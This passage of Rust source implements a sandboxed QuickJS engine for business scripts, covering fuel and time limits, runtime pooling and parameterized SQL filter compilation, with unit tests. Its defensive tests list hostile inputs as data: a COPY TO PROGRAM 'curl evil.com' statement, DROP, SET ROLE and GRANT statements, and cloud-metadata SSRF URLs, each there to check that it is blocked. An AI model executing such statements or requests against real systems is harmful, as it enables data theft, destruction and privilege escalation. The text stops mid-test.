use rquickjs::{Class, Context, Ctx, Exception, Function, Runtime};
use serde_json::Value as JsonValue;
use std::collections::HashMap;
use std::sync::atomic::{AtomicU8, AtomicU64, Ordering};
use std::sync::{Arc, Mutex};

// Warm initialized (Runtime, Context, host bindings, prelude) pooled in RUNTIME_POOL (bounded by MAX_POOL_CAPACITY).
use std::time::{Duration, Instant};
use uuid::Uuid;

use bosc_ir::TriggerEventIR;
use crate::db_session::{DbSession, run_blocking};
use crate::execution_engine::{ExecScope, ExecutionEngine};
use crate::{
    RuntimeError, SessionContext, event_engine::EventRegistry, sidecar_host::SidecarHost,
    wasm_engine::WasmEngine,
};

/// QuickJS polls its interrupt handler once every this many interpreter steps (function
/// calls and loop back-edges), so fuel is metered and reported in blocks of this size.
pub const FUEL_STEPS_PER_TICK: u64 = 10_000;
/// Default sandboxed instruction budget for one codeunit/procedure call.
/// Sized so real auth/setup flows (dozens of host SQL/crypto calls at
/// [`HOST_FUEL_TICKS_PER_CALL`] each) complete; chatty infinite host loops still trip.
pub const DEFAULT_MAX_FUEL: u64 = 1_000_000;
/// Pre-host-metering analyzer stamp; treat as unset so installed packages pick up [`DEFAULT_MAX_FUEL`].
pub const LEGACY_DEFAULT_MAX_FUEL: u64 = 100_000;
/// Each host call (SQL/HTTP/rules/WASM/sidecar) debits this many fuel ticks so chatty host loops
/// cannot outrun the interpreter budget while only burning wall time.
pub const HOST_FUEL_TICKS_PER_CALL: u64 = 1;
/// `findMany` without `take` refuses to materialize more rows than this instead of truncating.
pub const MAX_UNPAGED_ROWS: usize = 2_000;
pub(super) const MAX_CALL_DEPTH: u32 = 32;

/// Per-request ceiling for `ctx.http.*`; the script's remaining wall-clock budget can shorten it.
pub(super) const OUTBOUND_HTTP_TIMEOUT: Duration = Duration::from_secs(5);

/// Upper bound for one script SQL statement; the remaining wall-clock budget can shorten it.
pub const SCRIPT_STATEMENT_TIMEOUT_CAP: Duration = Duration::from_secs(15);

/// Resource ceilings for one QuickJS execution.
#[derive(Debug, Clone, Copy)]
pub struct ExecutionLimits {
    pub memory_bytes: usize,
    pub stack_bytes: usize,
    pub max_fuel: u64,
    pub max_wall_time: Duration,
}

impl Default for ExecutionLimits {
    fn default() -> Self {
        Self {
            memory_bytes: 8 * 1024 * 1024,
            stack_bytes: 512 * 1024,
            max_fuel: DEFAULT_MAX_FUEL,
            max_wall_time: Duration::from_secs(30),
        }
    }
}

/// Resolve the fuel budget for a codeunit, upgrading the legacy analyzer stamp (`100_000`)
/// that predated per-host-call metering (too small for AuthManager.Authenticate and similar).
pub fn effective_codeunit_fuel(max_fuel: Option<u64>) -> u64 {
    match max_fuel {
        Some(f) if f == LEGACY_DEFAULT_MAX_FUEL => DEFAULT_MAX_FUEL,
        Some(f) => f.max(1),
        None => DEFAULT_MAX_FUEL,
    }
}

impl ExecutionLimits {
    pub fn with_fuel(max_fuel: Option<u64>) -> Self {
        let mut limits = Self::default();
        if let Some(f) = max_fuel {
            limits.max_fuel = f.max(1);
        }
        limits
    }

    /// High-capacity limits for trusted batch document posting, reporting, and BNW daemon worker tasks.
    pub fn for_batch() -> Self {
        Self {
            memory_bytes: 32 * 1024 * 1024,
            stack_bytes: 1024 * 1024,
            max_fuel: 1_000_000,
            max_wall_time: Duration::from_secs(120),
        }
    }
}

pub(super) const TRIP_NONE: u8 = 0;
pub(super) const TRIP_FUEL: u8 = 1;
pub(super) const TRIP_TIME: u8 = 2;

/// One per-invocation budget: interpreter fuel plus a single wall-clock deadline that also covers
/// time spent inside host calls (SQL, HTTP, rules, WASM). The deadline is checked on every
/// interrupt and before every host call; once tripped, every later interrupt aborts the script,
/// so a `try/catch` around a host call cannot swallow the trip.
#[derive(Default)]
pub(super) struct FuelMeter {
    ticks: AtomicU64,
    max_ticks: AtomicU64,
    deadline: Mutex<Option<Instant>>,
    tripped: AtomicU8,
}

impl FuelMeter {
    pub(super) fn reset(&self, limits: &ExecutionLimits) {
        self.ticks.store(0, Ordering::SeqCst);
        self.max_ticks.store(
            limits.max_fuel.div_ceil(FUEL_STEPS_PER_TICK).max(1),
            Ordering::SeqCst,
        );
        *self.deadline.lock().unwrap_or_else(|p| p.into_inner()) =
            Instant::now().checked_add(limits.max_wall_time);
        self.tripped.store(TRIP_NONE, Ordering::SeqCst);
    }

    fn deadline(&self) -> Option<Instant> {
        *self.deadline.lock().unwrap_or_else(|p| p.into_inner())
    }

    pub(super) fn on_interrupt(&self) -> bool {
        if self.tripped.load(Ordering::Relaxed) != TRIP_NONE {
            return true;
        }
        let ticks = self.ticks.fetch_add(1, Ordering::Relaxed) + 1;
        if ticks >= self.max_ticks.load(Ordering::Relaxed) {
            self.tripped.store(TRIP_FUEL, Ordering::SeqCst);
            return true;
        }
        if self.deadline().is_some_and(|d| Instant::now() >= d) {
            self.tripped.store(TRIP_TIME, Ordering::SeqCst);
            return true;
        }
        false
    }

    /// Time left before the invocation deadline; `None` when no deadline is armed.
    pub(super) fn remaining(&self) -> Option<Duration> {
        self.deadline()
            .map(|d| d.saturating_duration_since(Instant::now()))
    }

    /// Refuse a host call once the deadline has passed, and latch the trip so the interpreter
    /// aborts at its next interrupt even if the script catches the error.
    pub(super) fn check_deadline(&self) -> Result<(), RuntimeError> {
        if self.tripped.load(Ordering::Relaxed) == TRIP_TIME
            || self.remaining().is_some_and(|r| r.is_zero())
        {
            self.tripped.store(TRIP_TIME, Ordering::SeqCst);
            return Err(RuntimeError::Execution(
                "Execution wall-clock limit exceeded: the script ran past its deadline (host calls included)"
                    .to_string(),
            ));
        }
        Ok(())
    }

    /// Debit fuel for one host call. Trips fuel when the shared tick budget is exhausted.
    pub(super) fn charge_host(&self, ticks: u64) -> Result<(), RuntimeError> {
        if ticks == 0 {
            return Ok(());
        }
        if self.tripped.load(Ordering::Relaxed) == TRIP_FUEL {
            return Err(RuntimeError::Execution(
                "Execution fuel limit exceeded during host call".to_string(),
            ));
        }
        let used = self.ticks.fetch_add(ticks, Ordering::Relaxed) + ticks;
        if used >= self.max_ticks.load(Ordering::Relaxed) {
            self.tripped.store(TRIP_FUEL, Ordering::SeqCst);
            return Err(RuntimeError::Execution(
                "Execution fuel limit exceeded: host calls exhausted the script fuel budget"
                    .to_string(),
            ));
        }
        Ok(())
    }

    /// `statement_timeout` for the next script SQL statement: the remaining budget, capped.
    pub(super) fn statement_timeout(&self) -> Duration {
        self.remaining()
            .map(|r| r.min(SCRIPT_STATEMENT_TIMEOUT_CAP))
            .unwrap_or(SCRIPT_STATEMENT_TIMEOUT_CAP)
            .max(Duration::from_millis(1))
    }

    pub(super) fn fuel_used(&self) -> u64 {
        self.ticks.load(Ordering::SeqCst) * FUEL_STEPS_PER_TICK
    }

    pub(super) fn tripped(&self) -> u8 {
        self.tripped.load(Ordering::SeqCst)
    }
}

#[cfg(test)]
mod effective_fuel_tests {
    use super::{DEFAULT_MAX_FUEL, LEGACY_DEFAULT_MAX_FUEL, effective_codeunit_fuel};

    #[test]
    fn legacy_stamp_upgrades_to_default() {
        assert_eq!(
            effective_codeunit_fuel(Some(LEGACY_DEFAULT_MAX_FUEL)),
            DEFAULT_MAX_FUEL
        );
        assert_eq!(effective_codeunit_fuel(None), DEFAULT_MAX_FUEL);
        assert_eq!(effective_codeunit_fuel(Some(50_000)), 50_000);
        assert_eq!(effective_codeunit_fuel(Some(2_000_000)), 2_000_000);
    }
}

#[cfg(test)]
mod fuel_meter_tests {
    use super::*;

    #[test]
    fn charge_host_trips_when_budget_exhausted() {
        let meter = FuelMeter::default();
        let limits = ExecutionLimits {
            max_fuel: FUEL_STEPS_PER_TICK, // 1 tick budget
            ..ExecutionLimits::default()
        };
        meter.reset(&limits);
        let err = meter
            .charge_host(HOST_FUEL_TICKS_PER_CALL)
            .expect_err("first host call with 1-tick budget should trip");
        assert!(
            err.to_string().contains("fuel"),
            "expected fuel error, got {err}"
        );
        assert_eq!(meter.tripped(), TRIP_FUEL);
    }

    #[test]
    fn charge_host_allows_calls_within_budget() {
        let meter = FuelMeter::default();
        let limits = ExecutionLimits {
            max_fuel: FUEL_STEPS_PER_TICK * 5,
            ..ExecutionLimits::default()
        };
        meter.reset(&limits);
        for _ in 0..4 {
            meter
                .charge_host(HOST_FUEL_TICKS_PER_CALL)
                .expect("host call within budget");
        }
        assert_eq!(meter.tripped(), TRIP_NONE);
        assert_eq!(meter.fuel_used(), FUEL_STEPS_PER_TICK * 4);
    }
}

/// Host services reachable from BOS-Script (`ctx.wasm`, `ctx.sidecar`, `ctx.events`, `ctx.rules`).
#[derive(Clone, Default)]
pub struct ScriptServices {
    pub wasm: Option<Arc<WasmEngine>>,
    pub sidecars: Option<Arc<SidecarHost>>,
    pub events: Option<Arc<EventRegistry>>,
    pub bytecode_cache: Option<Arc<crate::BytecodeCache>>,
    pub meta_cache: Option<moka::sync::Cache<String, crate::MetaObjectDetails>>,
    pub prepared_statements: Option<Arc<crate::PreparedStatementRegistry>>,
    pub rules_engine: Option<Arc<crate::RulesEngine>>,
    pub email_config: Option<Arc<arc_swap::ArcSwap<crate::node_config::EmailSection>>>,
}

/// One script invocation scheduled through [`QuickJsEngine::run_script`].
pub struct ScriptCall {
    pub table_name: String,
    pub trigger_name: String,
    pub script: String,
    pub bytecode: Option<crate::bytecode_cache::BytecodePayload>,
    pub data: JsonValue,
    pub x_rec: Option<JsonValue>,
    pub limits: ExecutionLimits,
    /// Answers already given by the caller for `ctx.ui.confirm`. An unanswered confirm throws.
    pub ui_answers: std::collections::HashMap<String, bool>,
}

#[derive(Debug, Clone)]
pub struct ScriptRun {
    pub data: JsonValue,
    pub logs: Vec<String>,
    pub fuel_used: u64,
    /// Value returned by the script, when it used `return`. Absent when the script falls off the end.
    pub return_value: Option<JsonValue>,
    pub notifications: Vec<crate::Notification>,
}

use std::sync::atomic::AtomicBool;

pub(in crate::quickjs_engine) struct WarmContextState {
    pub(in crate::quickjs_engine) bridge: Mutex<Option<Arc<HostBridge>>>,
    pub(in crate::quickjs_engine) return_slot: Mutex<Option<String>>,
    pub(in crate::quickjs_engine) notifications: Mutex<Vec<crate::Notification>>,
    pub(in crate::quickjs_engine) poisoned: AtomicBool,
}

impl WarmContextState {
    pub(in crate::quickjs_engine) fn new() -> Self {
        Self {
            bridge: Mutex::new(None),
            return_slot: Mutex::new(None),
            notifications: Mutex::new(Vec::new()),
            poisoned: AtomicBool::new(false),
        }
    }

    /// The bound host bridge. Every host function goes through here, so this is also where a
    /// host call is refused once the invocation deadline has passed or fuel is exhausted.
    pub(in crate::quickjs_engine) fn current_bridge(&self) -> Result<Arc<HostBridge>, RuntimeError> {
        let bridge = self
            .bridge
            .lock()
            .unwrap_or_else(|p| p.into_inner())
            .as_ref()
            .cloned()
            .ok_or_else(|| {
                RuntimeError::Internal("QuickJS host bridge is not bound to active call".to_string())
            })?;
        bridge.meter.check_deadline()?;
        bridge.meter.charge_host(HOST_FUEL_TICKS_PER_CALL)?;
        Ok(bridge)
    }
}

pub(in crate::quickjs_engine) struct WarmQuickJsContext {
    pub(in crate::quickjs_engine) runtime: Runtime,
    pub(in crate::quickjs_engine) context: Context,
    pub(in crate::quickjs_engine) state: Arc<WarmContextState>,
}

pub struct QuickJsEngine {
    warm: Option<WarmQuickJsContext>,
    services: ScriptServices,
    limits: ExecutionLimits,
    meter: Arc<FuelMeter>,
    call_depth: u32,
    return_slot: Arc<Mutex<Option<String>>>,
    ui_answers: std::collections::HashMap<String, bool>,
    notifications: Arc<Mutex<Vec<crate::Notification>>>,
    request_meta: crate::RequestMeta,
}

static RUNTIME_POOL: std::sync::LazyLock<Mutex<Vec<WarmQuickJsContext>>> =
    std::sync::LazyLock::new(|| Mutex::new(Vec::with_capacity(32)));
const MAX_POOL_CAPACITY: usize = 32;

pub(in crate::quickjs_engine) fn checkout_warm_context() -> Result<WarmQuickJsContext, RuntimeError> {
    if let Ok(mut pool) = RUNTIME_POOL.lock() {
        if let Some(warm) = pool.pop() {
            return Ok(warm);
        }
    }
    WarmQuickJsContext::build_fresh()
}

impl Drop for QuickJsEngine {
    fn drop(&mut self) {
        if let Some(warm) = self.warm.take() {
            warm.runtime.set_interrupt_handler(None);
            if let Ok(mut b) = warm.state.bridge.lock() {
                *b = None;
            }
            if let Ok(mut r) = warm.state.return_slot.lock() {
                *r = None;
            }
            if let Ok(mut n) = warm.state.notifications.lock() {
                n.clear();
            }
            if warm.state.poisoned.load(Ordering::SeqCst) {
                return;
            }
            warm.runtime.run_gc();
            if let Ok(mut pool) = RUNTIME_POOL.lock() {
                if pool.len() < MAX_POOL_CAPACITY {
                    pool.push(warm);
                }
            }
        }
    }
}

#[derive(Debug, Clone)]
struct ColumnMeta {
    sql_type: String,
    generated: bool,
}

#[derive(Debug, Clone)]
pub(super) struct TableMeta {
    physical: String,
    columns: HashMap<String, ColumnMeta>,
    key_column: String,
    data_per_company: bool,
    is_immutable_ledger: bool,
    flow_fields: Vec<(String, String)>,
}

impl TableMeta {
    pub(super) fn has(&self, col: &str) -> bool {
        self.columns.contains_key(col)
    }

    pub(super) fn quoted(&self) -> String {
        format!("\"{}\"", self.physical)
    }

    pub(super) fn row_json_expr(&self) -> String {
        if self.flow_fields.is_empty() {
            "to_jsonb(t.*)".to_string()
        } else {
            let pairs = self
                .flow_fields
                .iter()
                .map(|(name, subq)| format!("'{}', ({})", name.replace('\'', "''"), subq))
                .collect::<Vec<_>>()
                .join(", ");
            format!("(to_jsonb(t.*) || jsonb_build_object({}))", pairs)
        }
    }

    pub(super) fn type_of(&self, col: &str) -> Option<&str> {
        self.columns.get(col).map(|c| c.sql_type.as_str())
    }

    pub(super) fn is_json(&self, col: &str) -> bool {
        self.type_of(col)
            .map(|t| t.starts_with("json"))
            .unwrap_or(false)
    }

    /// Placeholder cast to the column's real PostgreSQL type, so every value can be sent as text.
    pub(super) fn placeholder(&self, idx: usize, col: &str) -> String {
        match self.type_of(col) {
            Some(t) => format!("${}::{}", idx, t),
            None => format!("${}", idx),
        }
    }

    pub(super) fn bind_value(&self, col: &str, v: &JsonValue) -> Option<String> {
        if self.is_json(col) {
            return if v.is_null() {
                None
            } else {
                Some(v.to_string())
            };
        }
        json_to_text(v)
    }

    /// Predicate selecting one record by its business key, or by `_id` when given a UUID.
    /// Returns `None` when the value cannot possibly match the key column type.
    pub(super) fn key_predicate(&self, key: &str, idx: usize) -> Option<String> {
        let is_uuid = Uuid::parse_str(key).is_ok();
        let mut preds = Vec::new();
        if is_uuid && self.has("_id") && self.key_column != "_id" {
            preds.push(format!("t.\"_id\" = ${}::uuid", idx));
        }
        let col = &self.key_column;
        let ty = self.type_of(col).unwrap_or("text");
        let integer = matches!(ty, "integer" | "bigint" | "smallint");
        let compatible = if integer {
            key.trim().parse::<i64>().is_ok()
        } else if ty == "uuid" {
            is_uuid
        } else {
            true
        };
        if compatible {
            let typed =
                integer || matches!(ty, "uuid" | "text" | "bpchar") || ty.starts_with("character");
            preds.push(if typed {
                format!("t.\"{}\" = ${}::{}", col, idx, ty)
            } else {
                format!("t.\"{}\"::text = ${}", col, idx)
            });
        }
        match preds.len() {
            0 => None,
            1 => preds.pop(),
            _ => Some(format!("({})", preds.join(" OR "))),
        }
    }
}

pub(super) fn json_to_text(v: &JsonValue) -> Option<String> {
    match v {
        JsonValue::Null => None,
        JsonValue::String(s) => Some(s.clone()),
        JsonValue::Number(n) => Some(n.to_string()),
        JsonValue::Bool(b) => Some(b.to_string()),
        other => Some(other.to_string()),
    }
}

/// Map a script-facing field name (`customerNo`, `_id`) to its SQL column name.
pub(super) fn column_name(key: &str) -> Result<String, RuntimeError> {
    let col = if key.starts_with('_') {
        key.to_string()
    } else {
        crate::to_snake_case(key)
    };
    crate::sanitize_identifier(&col)
}

pub(super) fn physical_table_name(table: &str) -> Result<String, RuntimeError> {
    let clean = crate::to_snake_case(table.trim().trim_matches('"')).to_lowercase();
    crate::sanitize_identifier(&clean)
}

/// Columns the runtime maintains itself; scripts cannot write them directly.
pub(super) const SYSTEM_MANAGED: &[&str] = &[
    "_id",
    "_tenant_id",
    "_company_id",
    "_created_at",
    "_created_by",
    "_updated_at",
    "_updated_by",
    "_system_version",
];

pub(super) const RESERVED_QUERY_KEYS: &[&str] = &["where", "orderBy", "take", "skip", "select"];

/// Compile a BOS filter object into a parameterized SQL predicate over alias `t`.
/// `type_of` resolves a column's PostgreSQL type so parameters are cast correctly.
pub(super) fn append_where_map(
    where_obj: &serde_json::Map<String, JsonValue>,
    type_of: &dyn Fn(&str) -> Option<String>,
    clauses: &mut Vec<String>,
    params: &mut Vec<Option<String>>,
) -> Result<(), RuntimeError> {
    let ph = |params: &mut Vec<Option<String>>, col: &str, v: &JsonValue| -> String {
        let ty = type_of(col);
        let is_json = ty
            .as_deref()
            .map(|t| t.starts_with("json"))
            .unwrap_or(false);
        params.push(if is_json {
            Some(v.to_string())
        } else {
            json_to_text(v)
        });
        match ty {
            Some(t) => format!("${}::{}", params.len(), t),
            None => format!("${}", params.len()),
        }
    };
    let text_ph = |params: &mut Vec<Option<String>>, v: &JsonValue| -> String {
        params.push(json_to_text(v));
        format!("${}::text", params.len())
    };

    for (k, v) in where_obj {
        if RESERVED_QUERY_KEYS.contains(&k.as_str()) {
            continue;
        }
        if k == "OR" || k == "AND" {
            let arr = v.as_array().ok_or_else(|| {
                RuntimeError::Internal(format!(
                    "Filter group '{}' must be an array of filter objects",
                    k
                ))
            })?;
            let joiner = if k == "OR" { " OR " } else { " AND " };
            let mut groups = Vec::new();
            for item in arr {
                let sub = item.as_object().ok_or_else(|| {
                    RuntimeError::Internal(format!(
                        "Filter group '{}' must contain only objects",
                        k
                    ))
                })?;
                let mut sub_clauses = Vec::new();
                append_where_map(sub, type_of, &mut sub_clauses, params)?;
                if !sub_clauses.is_empty() {
                    groups.push(format!("({})", sub_clauses.join(" AND ")));
                }
            }
            if !groups.is_empty() {
                clauses.push(format!("({})", groups.join(joiner)));
            }
            continue;
        }

        let col = column_name(k)?;
        if v.is_null() {
            clauses.push(format!("t.\"{}\" IS NULL", col));
            continue;
        }
        let Some(op_obj) = v.as_object().filter(|_| {
            !type_of(&col)
                .map(|t| t.starts_with("json"))
                .unwrap_or(false)
        }) else {
            let p = ph(params, &col, v);
            clauses.push(format!("t.\"{}\" = {}", col, p));
            continue;
        };
        for (op, op_val) in op_obj {
            match op.as_str() {
                "eq" | "ne" | "not" if op_val.is_null() => {
                    let kw = if op == "eq" { "IS NULL" } else { "IS NOT NULL" };
                    clauses.push(format!("t.\"{}\" {}", col, kw));
                }
                "eq" | "ne" | "not" | "gt" | "gte" | "lt" | "lte" => {
                    let sql_op = match op.as_str() {
                        "eq" => "=",
                        "ne" | "not" => "<>",
                        "gt" => ">",
                        "gte" => ">=",
                        "lt" => "<",
                        _ => "<=",
                    };
                    let p = ph(params, &col, op_val);
                    clauses.push(format!("t.\"{}\" {} {}", col, sql_op, p));
                }
                "contains" => {
                    let p = text_ph(params, op_val);
                    clauses.push(format!("t.\"{}\"::text ILIKE '%' || {} || '%'", col, p));
                }
                "startsWith" => {
                    let p = text_ph(params, op_val);
                    clauses.push(format!("t.\"{}\"::text ILIKE {} || '%'", col, p));
                }
                "endsWith" => {
                    let p = text_ph(params, op_val);
                    clauses.push(format!("t.\"{}\"::text ILIKE '%' || {}", col, p));
                }
                "ilike" => {
                    let p = text_ph(params, op_val);
                    clauses.push(format!("t.\"{}\"::text ILIKE {}", col, p));
                }
                "like" => {
                    let p = text_ph(params, op_val);
                    clauses.push(format!("t.\"{}\"::text LIKE {}", col, p));
                }
                "isNull" => {
                    let kw = if op_val.as_bool().unwrap_or(true) {
                        "IS NULL"
                    } else {
                        "IS NOT NULL"
                    };
                    clauses.push(format!("t.\"{}\" {}", col, kw));
                }
                "in" | "notIn" => {
                    let arr = op_val.as_array().ok_or_else(|| {
                        RuntimeError::Internal(format!(
                            "Filter operator '{}' on '{}' expects an array",
                            op, k
                        ))
                    })?;
                    if arr.is_empty() {
                        clauses.push(if op == "in" {
                            "FALSE".to_string()
                        } else {
                            "TRUE".to_string()
                        });
                    } else {
                        let phs: Vec<String> =
                            arr.iter().map(|item| ph(params, &col, item)).collect();
                        let kw = if op == "notIn" { "NOT IN" } else { "IN" };
                        clauses.push(format!("t.\"{}\" {} ({})", col, kw, phs.join(", ")));
                    }
                }
                other => {
                    return Err(RuntimeError::Internal(format!(
                        "Unsupported filter operator '{}' on field '{}'",
                        other, k
                    )));
                }
            }
        }
    }
    Ok(())
}

/// WHERE clause from `{ where: {...} }` or the shorthand `{ field: value }` form.
pub(super) fn compile_where(
    opts: &JsonValue,
    type_of: &dyn Fn(&str) -> Option<String>,
) -> Result<(String, Vec<Option<String>>), RuntimeError> {
    let mut clauses = Vec::new();
    let mut params = Vec::new();
    if let Some(where_obj) = opts.get("where").and_then(|w| w.as_object()) {
        append_where_map(where_obj, type_of, &mut clauses, &mut params)?;
    } else if let Some(root) = opts.as_object() {
        append_where_map(root, type_of, &mut clauses, &mut params)?;
    }
    let sql = if clauses.is_empty() {
        String::new()
    } else {
        format!("WHERE {}", clauses.join(" AND "))
    };
    Ok((sql, params))
}

pub(super) fn parse_opts(json: &str) -> Result<JsonValue, RuntimeError> {
    if json.trim().is_empty() {
        return Ok(serde_json::json!({}));
    }
    serde_json::from_str(json)
        .map_err(|e| RuntimeError::Internal(format!("Invalid query options JSON: {}", e)))
}

pub(super) fn js_error(ctx: &Ctx<'_>, e: RuntimeError) -> rquickjs::Error {
    // Throw the inner message only — `Display` prefixes `Execution error:` / `Database error:`
    // and re-wrapping those strings through RuntimeError::Execution nests the label.
    Exception::throw_message(ctx, &e.detail_message())
}


mod decimal;
pub mod prelude;
mod vm;
pub mod host_bridge;
pub use host_bridge::invalidate_global_table_meta_cache;
pub use host_bridge::{is_private_or_reserved_ip, is_reserved_or_private_http_host, refuse_unreal_http};
use host_bridge::*;
pub use host_bridge::{is_circuit_open, record_circuit_failure, record_circuit_success};

#[cfg(test)]
mod tests {
    use super::*;
    #[cfg(feature = "wasm")]
    use crate::EventSubscriber;

    pub(super) fn run(engine: &QuickJsEngine, script: &str, data: &mut JsonValue) -> Result<(), RuntimeError> {
        let mut logs = Vec::new();
        engine.execute_trigger(
            "Note",
            "onInsert",
            script,
            data,
            None,
            &SessionContext::default(),
            None,
            &mut logs,
        )
    }

    #[test]
    pub(super) fn test_quickjs_engine_execution() {
        let engine = QuickJsEngine::new().expect("Failed to create engine");
        let mut data = serde_json::json!({
            "username": "alice",
            "password": "Password123!",
            "email": "ALICE@EXAMPLE.COM"
        });
        let script = r#"
            if (!rec.username) throw new Error("Username is required");
            if (rec.password) {
                const salt = ctx.crypto.randomBytes(8).toHex();
                if (salt.length !== 16) throw new Error("randomBytes(8) must yield 16 hex chars");
                rec.passwordHash = `$sha256$${salt}$${ctx.crypto.sha256(salt + rec.password)}`;
                delete rec.password;
            }
            rec.email = rec.email.toLowerCase().trim();
            rec.processedBy = "QuickJS-Engine";
            ctx.audit.log("User processed successfully");
        "#;
        run(&engine, script, &mut data).expect("execution");
        assert!(data.get("password").is_none());
        assert!(
            data.get("passwordHash")
                .and_then(|v| v.as_str())
                .is_some_and(|h| h.starts_with("$sha256$"))
        );
        assert_eq!(
            data.get("email").and_then(|v| v.as_str()),
            Some("alice@example.com")
        );
        assert_eq!(
            data.get("processedBy").and_then(|v| v.as_str()),
            Some("QuickJS-Engine")
        );
    }

    #[test]
    pub(super) fn test_random_bytes_lengths() {
        let engine = QuickJsEngine::new().expect("engine");
        let mut data = serde_json::json!({});
        let script = r#"
            rec.lens = [1, 16, 33, 100].map(n => ctx.crypto.randomBytes(n).toHex().length);
        "#;
        run(&engine, script, &mut data).expect("execution");
        assert_eq!(data.get("lens"), Some(&serde_json::json!([2, 32, 66, 200])));
    }

    #[test]
    pub(super) fn test_data_access_without_session_throws() {
        let engine = QuickJsEngine::new().expect("engine");
        for call in [
            "Customer.get('C1')",
            "Customer.findMany({ where: { name: 'x' } })",
            "Customer.count()",
            "Customer.exists({ name: 'x' })",
            "Customer.create({ name: 'x' })",
            "Customer.modifyAll({ name: 'y' }, {})",
            "ctx.db.query('SELECT 1')",
            "ctx.call('Posting', 'run', {})",
            "ctx.workflow.transition('Note', 'N1', 'release')",
        ] {
            let mut data = serde_json::json!({});
            let err = run(&engine, call, &mut data).expect_err(call);
            assert!(
                err.to_string().contains("Database access is unavailable"),
                "{} -> unexpected error: {}",
                call,
                err
            );
        }
    }

    #[test]
    pub(super) fn test_host_errors_are_catchable_in_script() {
        let engine = QuickJsEngine::new().expect("engine");
        let mut data = serde_json::json!({});
        let script = r#"
            try { Customer.get("C1"); rec.caught = false; }
            catch (e) { rec.caught = String(e.message).includes("Database access is unavailable"); }
        "#;
        run(&engine, script, &mut data).expect("execution");
        assert_eq!(data.get("caught").and_then(|v| v.as_bool()), Some(true));
    }

    #[test]
    pub(super) fn test_number_series_host_api_removed() {
        let engine = QuickJsEngine::new().expect("engine");
        let mut data = serde_json::json!({});
        let script = r#"
            rec.hasNumSeries = typeof ctx.numSeries !== "undefined";
            rec.hasHostFn = typeof globalThis.__host_num_series_next !== "undefined";
        "#;
        run(&engine, script, &mut data).expect("execution");
        assert_eq!(
            data.get("hasNumSeries").and_then(|v| v.as_bool()),
            Some(false)
        );
        assert_eq!(data.get("hasHostFn").and_then(|v| v.as_bool()), Some(false));
        assert!(!QuickJsEngine::generate_ambient_dts().contains("numSeries"));
    }

    #[test]
    pub(super) fn test_ledger_and_dimension_host_apis_removed() {
        let engine = QuickJsEngine::new().expect("engine");
        let mut data = serde_json::json!({});
        let script = r#"
            rec.hasPostLedger = typeof ctx.postLedger !== "undefined";
            rec.hasDimension = typeof ctx.dimension !== "undefined";
        "#;
        run(&engine, script, &mut data).expect("execution");
        assert_eq!(
            data.get("hasPostLedger").and_then(|v| v.as_bool()),
            Some(false)
        );
        assert_eq!(
            data.get("hasDimension").and_then(|v| v.as_bool()),
            Some(false)
        );
        let dts = QuickJsEngine::generate_ambient_dts();
        assert!(!dts.contains("postLedger") && !dts.contains("dimension:"));
    }

    #[test]
    pub(super) fn confirm_throws_until_the_caller_answers() {
        let engine = QuickJsEngine::new().expect("engine");
        let mut data = serde_json::json!({});
        let err = run(
            &engine,
            r#"rec.ok = ctx.ui.confirm("Delete this order?");"#,
            &mut data,
        )
        .unwrap_err();
        assert!(err.to_string().contains("ConfirmRequired"), "{err}");

        let mut engine = QuickJsEngine::new().expect("engine");
        engine
            .ui_answers
            .insert("Delete this order?".to_string(), false);
        let mut data = serde_json::json!({});
        run(
            &engine,
            r#"rec.ok = ctx.ui.confirm("Delete this order?");"#,
            &mut data,
        )
        .expect("answered");
        assert_eq!(data.get("ok").and_then(|v| v.as_bool()), Some(false));
    }

    #[test]
    pub(super) fn http_refuses_reserved_hosts_and_fake_schemes() {
        assert!(refuse_unreal_http("mock://orders").is_err());
        assert!(refuse_unreal_http("https://example.com/orders").is_err());
        assert!(refuse_unreal_http("https://api.example.org/v1").is_err());
        // SSRF: Loopback, IMDS and metadata services must be refused
        assert!(refuse_unreal_http("https://127.0.0.1:3000/health").is_err());
        assert!(refuse_unreal_http("http://localhost:8080/admin").is_err());
        assert!(refuse_unreal_http("http://169.254.169.254/latest/meta-data/").is_err());
        assert!(refuse_unreal_http("http://metadata.google.internal/computeMetadata/v1/").is_err());
        assert!(refuse_unreal_http("http://[::1]:5432/status").is_err());
        assert!(refuse_unreal_http("http://10.0.1.5:8000/internal").is_err());
        assert!(refuse_unreal_http("http://192.168.1.1/router").is_err());
    }

    #[test]
    pub(super) fn crypto_uuidv7_random_uuid_and_hmac() {
        let engine = QuickJsEngine::new().expect("engine");
        let mut data = serde_json::json!({});
        run(
            &engine,
            r#"
            rec.u7 = ctx.crypto.uuidv7();
            rec.u4 = ctx.crypto.randomUUID();
            rec.hmac = ctx.crypto.hmacSha256("secret_key", "message_content");
            "#,
            &mut data,
        )
        .expect("crypto functions must succeed");

        let u7 = data.get("u7").and_then(|v| v.as_str()).expect("u7 string");
        assert_eq!(u7.len(), 36);
        assert_eq!(&u7[14..15], "7", "UUIDv7 must have version 7 digit: {}", u7);

        let u4 = data.get("u4").and_then(|v| v.as_str()).expect("u4 string");
        assert_eq!(u4.len(), 36);
        assert_eq!(&u4[14..15], "4", "UUIDv4 must have version 4 digit: {}", u4);

        let hmac = data.get("hmac").and_then(|v| v.as_str()).expect("hmac string");
        assert_eq!(hmac.len(), 64, "HMAC-SHA256 must yield 64 hex characters");
    }

    #[test]
    pub(super) fn test_guard_raw_sql_blocks_privileged_and_destructive_statements() {
        assert!(guard_raw_sql("DROP TABLE customers").is_err());
        assert!(guard_raw_sql("DROP/**/TABLE/**/customers").is_err());
        assert!(guard_raw_sql("DROP\n  TABLE customers").is_err());
        assert!(guard_raw_sql("TRUNCATE ledger_entries").is_err());
        assert!(guard_raw_sql("COPY users TO PROGRAM 'curl evil.com'").is_err());
        assert!(guard_raw_sql("SET ROLE postgres").is_err());
        assert!(guard_raw_sql("SET  ROLE  superuser").is_err());
        assert!(guard_raw_sql("SET SESSION AUTHORIZATION postgres").is_err());
        assert!(guard_raw_sql("CREATE ROLE hacker").is_err());
        assert!(guard_raw_sql("GRANT ALL ON DATABASE app TO public").is_err());

        // Safe DML must pass
        assert!(guard_raw_sql("SELECT * FROM customer WHERE id = $1").is_ok());
        assert!(guard_raw_sql("UPDATE sales_header SET total = 100 WHERE id = $1").is_ok());
        assert!(guard_raw_sql("INSERT INTO vendor (code, name) VALUES ($1, $2)").is_ok());
    }

    #[test]
    pub(super) fn test_fuel_exhaustion_stops_infinite_loop() {
        let engine = QuickJsEngine::new().expect("engine");
        let mut data = serde_json::json!({});
        let started = Instant::now();
        let err =
